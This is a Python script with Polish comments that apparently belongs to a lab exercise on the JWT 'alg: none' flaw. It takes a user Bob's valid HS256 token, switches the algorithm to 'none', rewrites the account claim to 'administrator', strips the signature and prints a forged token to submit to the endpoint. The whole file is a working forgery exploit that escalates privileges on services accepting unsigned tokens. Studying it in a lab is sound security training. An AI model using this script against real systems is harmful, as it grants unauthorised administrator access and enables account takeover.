#!/usr/bin/env python3
"""
Atak "alg: none" na endpoint /jwt/none.

Bierze prawidłowy token Boba (HS256) wygenerowany przez request none-obtain-token
i przerabia go na token administratora bez podpisu:
  - header:  alg HS256 -> none
  - payload: account Bob -> administrator
  - signature: usunięta, ale kropka na końcu zostaje (wiele bibliotek tego wymaga)

Użycie:
    python3 forge_none_token.py "<token_Boba>"
"""
import base64
import json
import sys


def b64url_decode(part: str) -> bytes:
    pad = "=" * (-len(part) % 4)
    return base64.urlsafe_b64decode(part + pad)


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode().rstrip("=")


def main():
    if len(sys.argv) != 2:
        sys.exit("Użycie: python3 forge_none_token.py \"<token_Boba>\"")

    token = sys.argv[1].strip()
    header_b64, payload_b64 = token.split(".")[0], token.split(".")[1]

    header = json.loads(b64url_decode(header_b64))
    payload = json.loads(b64url_decode(payload_b64))

    print("Oryginalny header: ", header)
    print("Oryginalny payload:", payload)

    header["alg"] = "none"
    payload["account"] = "administrator"

    new_header = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    new_payload = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())

    # podpis usunięty, ale kropka na końcu pozostaje
    forged = f"{new_header}.{new_payload}."

    print("\nZmodyfikowany header: ", header)
    print("Zmodyfikowany payload:", payload)
    print("\n=== Sfałszowany token (wklej do jwt_token w none-send-token) ===")
    print(forged)


if __name__ == "__main__":
    main()
